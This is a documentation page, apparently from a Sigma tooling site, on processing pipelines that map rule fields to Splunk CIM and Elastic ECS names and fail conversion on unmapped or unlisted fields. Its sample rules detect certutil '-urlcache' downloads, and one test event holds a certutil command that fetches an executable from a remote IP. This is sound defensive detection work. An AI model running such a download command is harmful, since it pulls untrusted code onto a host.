---
icon: pipeline
title: Pipelines
description: Map rule fields to your schema, and fail on fields you have not mapped.
badges: ["processing pipelines"]
---

A Sigma rule uses generic field names such as `Image` and `CommandLine`, because it is meant to run on any platform. Your SIEM uses its own names, such as `process_path` in [Splunk's CIM](https://docs.splunk.com/Documentation/CIM/latest/User/Endpoint) or `process.executable` in [Elastic's ECS](https://www.elastic.co/docs/reference/ecs/ecs-process). If nothing bridges the two, the converted query asks for fields that your events do not have, and it matches nothing.

A [processing pipeline](https://sigmahq.io/docs/digging-deeper/pipelines.html) closes that gap during conversion. It rewrites the rule to fit your data, so the rule itself can stay the same everywhere.

## What a pipeline changes

Every team that converts Sigma rules ends up with at least one pipeline of its own, because no two deployments store events under the same names or in the same places. A pipeline can rename fields, add conditions and wrap the finished query. The one below renames the process fields to their CIM names and limits process creation rules to the `endpoint` index.

```sigma live targets="splunk" focus="6-8"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLine|contains: '-urlcache'
  condition: selection
level: high
```
```yaml pipeline focus="5-9,12-14"
name: Splunk CIM processes
priority: 100
transformations:
  - id: cim_processes
    type: field_name_mapping
    mapping:
      Image: process_path
      CommandLine: process
      ParentImage: parent_process_path
  - id: endpoint_index
    type: add_condition
    conditions:
      index: endpoint
    rule_conditions:
      - type: logsource
        category: process_creation
```

The query uses `process_path` and `process` in place of the Sigma names, and it carries the extra `index` condition. Edit either file and the query follows. Try adding `User: user` to the mapping, then use `User` in the rule.

Pipelines act at three stages of conversion, and the stage decides what a step can work on. Transformations change the rule itself, before any query text exists, which is why they can rename fields and add conditions. Postprocessing works on each finished query, and finalizers combine all the queries into one output.

| Step | Runs on | Examples |
| --- | --- | --- |
| `transformations` | The rule, before the query exists | `field_name_mapping`, `add_condition`, `change_logsource`, `replace_string` |
| `postprocessing` | Each finished query | `simple_template`, `embed`, `replace` |
| `finalizers` | All queries at once | `concat`, `json`, `template` |

Most steps should not apply to every rule. An index that holds process events is the wrong place to search for a DNS rule, for example. Every step can therefore carry conditions that test the [log source](/docs/sources), a field, a tag or any attribute of the rule. [Scoping to hosts](/docs/pipelines/scope) uses this to target domain controllers.

## Priority

A conversion rarely uses a single pipeline. There is usually the built-in pipeline for the backend plus one or more of your own, and when several of them touch the same rule, the order decides the result.

Pipelines run in order of `priority`, lowest first, and steps within a pipeline run top to bottom. Each step sees the rule as the previous step left it. A condition on `process.executable` therefore only matches after the step that renamed `Image`, and placed before that step it finds nothing.

The built-in pipelines for a SIEM usually sit below 100. Give your own pipeline 100 if it should work on their output, or a lower number if it needs to change a field before they map it.

## Failing on misnamed fields

Field names are case-sensitive in most SIEMs, and a single wrong letter is easy to miss in review. The rule below says `Commandline` instead of `CommandLine`. The conversion succeeds and the query it produces is valid, but it searches a field that no event has, so it never matches.

```sigma live targets="splunk" focus="8"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    Commandline|contains: '-urlcache'
  condition: selection
level: high
```
```json events
[
  {"_expect": true, "_note": "real download", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache -split -f http://203.0.113.7/a.exe a.exe"}
]
```

The test event is a real certutil download that the rule was written to catch. Nothing warns you about the typo, and in production the rule would stay silent.

A pipeline can prevent this by refusing fields it does not know. The `strict_field_mapping_failure` step fails the conversion when a field is neither renamed by a mapping nor already one of the target names.

```sigma live targets="splunk" focus="8"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    Image|endswith: '\certutil.exe'
    Commandline|contains: '-urlcache'
  condition: selection
level: high
```
```yaml pipeline focus="12-13"
name: Splunk CIM fields
priority: 100
transformations:
  - id: cim_processes
    type: field_name_mapping
    mapping:
      Image: process_path
      CommandLine: process
      ParentImage: parent_process_path
      User: user
      ComputerName: dest
  - id: fail_on_unmapped
    type: strict_field_mapping_failure
```

The mapping knows `CommandLine` but not `Commandline`, so the conversion stops with an error instead of producing a query. Fix the spelling in `rule.yml` and the query comes back with CIM field names.

## Allow-listing fields

Strict mapping catches fields that the pipeline has never heard of, but it cannot catch a mapping that is correct in general and wrong for your data. Elastic's `ecs_windows` pipeline maps `OriginalFileName` to `process.pe.original_file_name`, which is the right ECS name. An index filled by your own parser may not have that field, though, and a query that tests it will never match there.

An allow-list of the fields your index has catches this at conversion time.

> [!FIELD] CISA and FBI, 2023
> The Storm-0558 intrusion into Exchange Online was first spotted by a US agency through `MailItemsAccessed` audit events, which at the time came only with the premium audit tier ([CISA AA23-193A](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-193a)). Microsoft later [moved more than 30 log types](https://www.microsoft.com/en-us/security/blog/2023/07/19/expanding-cloud-logging-to-give-customers-deeper-security-visibility/) into the standard tier. A rule is only as good as the fields that exist in your index, and an allow-list makes that dependency visible.

```sigma live targets="esql@ecs_windows" focus="8"
title: Certutil download
logsource:
  product: windows
  category: process_creation
detection:
  selection:
    - Image|endswith: '\certutil.exe'
    - OriginalFileName: CertUtil.exe
  condition: selection
```
```yaml pipeline focus="5-6,13-16"
name: Fields in our index
priority: 100
transformations:
  - id: only_known_fields
    type: detection_item_failure
    message: This field is not in logs-windows.sysmon_operational
    field_name_cond_op: and
    field_name_conditions:
      - type: include_fields
        mode: re
        fields: ['.+']
      - type: exclude_fields
        mode: re
        fields:
          - '^process\.(executable|command_line|name|parent\.executable)$'
          - '^(host|user)\.name$'
```

`detection_item_failure` fails on every detection item that meets its conditions. Here the conditions select items that have a field name (`include_fields '.+'`) and whose field is not on the list (`exclude_fields`). The first condition matters because keyword-only items have no field name, and without it they would fail too.

> [!FIELD] sysmon-modular, 2026
> Which fields and events exist depends on your collector configuration as much as on your schema. The [sysmon-modular](https://github.com/olafhartong/sysmon-modular) project treats every configuration as a starting point and suggests separate profiles for workstations, servers and domain controllers. Build the allow-list from the profile you deployed, not from the schema documentation.

The pipeline runs at priority 100, after `ecs_windows`, so it checks the ECS names rather than the Sigma ones. `Image` becomes `process.executable` and passes the check, while `OriginalFileName` becomes a field that is not on the list. Delete the `OriginalFileName` line and the rule converts.

> [!TIP] Name the field in the message
> The YAML message is fixed text, so it cannot name the field that failed. Say which index the list guards instead, so that whoever reads the error knows which list to update. The [Kusto backend](https://github.com/AttackIQ/pySigma-backend-kusto/blob/main/sigma/pipelines/kusto_common/errors.py) does the same check in Python and includes the field name.

## CI checks

A failed conversion only helps if someone sees it. When people convert rules by hand, an error is easy to overlook or work around, but in a CI job it stops the rule from merging. Both checks above make `sigma convert` exit with an error.

```bash
sigma convert -t splunk -p pipelines/splunk_cim.yml rules/
# Error: The following fields are not mapped: Commandline
```

Run it on every pull request and a misspelled field never reaches the SIEM. [Testing rules](/docs/testing) covers the rest of the checks.

## References

- [SigmaHQ: Processing pipelines](https://sigmahq.io/docs/digging-deeper/pipelines.html)
- [SigmaHQ: Backends](https://sigmahq.io/docs/digging-deeper/backends.html)
- [pySigma: Transformations](https://github.com/SigmaHQ/pySigma/blob/main/sigma/processing/transformations/__init__.py)
- [pySigma: Failure transformations](https://github.com/SigmaHQ/pySigma/blob/main/sigma/processing/transformations/failure.py)
- [Splunk CIM: Endpoint data model](https://docs.splunk.com/Documentation/CIM/latest/User/Endpoint)
- [Elastic Common Schema: Process fields](https://www.elastic.co/docs/reference/ecs/ecs-process)
- [CISA AA23-193A: Enhanced monitoring to detect APT activity targeting Outlook Online](https://www.cisa.gov/news-events/cybersecurity-advisories/aa23-193a)
- [Microsoft: Expanding cloud logging (2023)](https://www.microsoft.com/en-us/security/blog/2023/07/19/expanding-cloud-logging-to-give-customers-deeper-security-visibility/)
- [sysmon-modular](https://github.com/olafhartong/sysmon-modular)
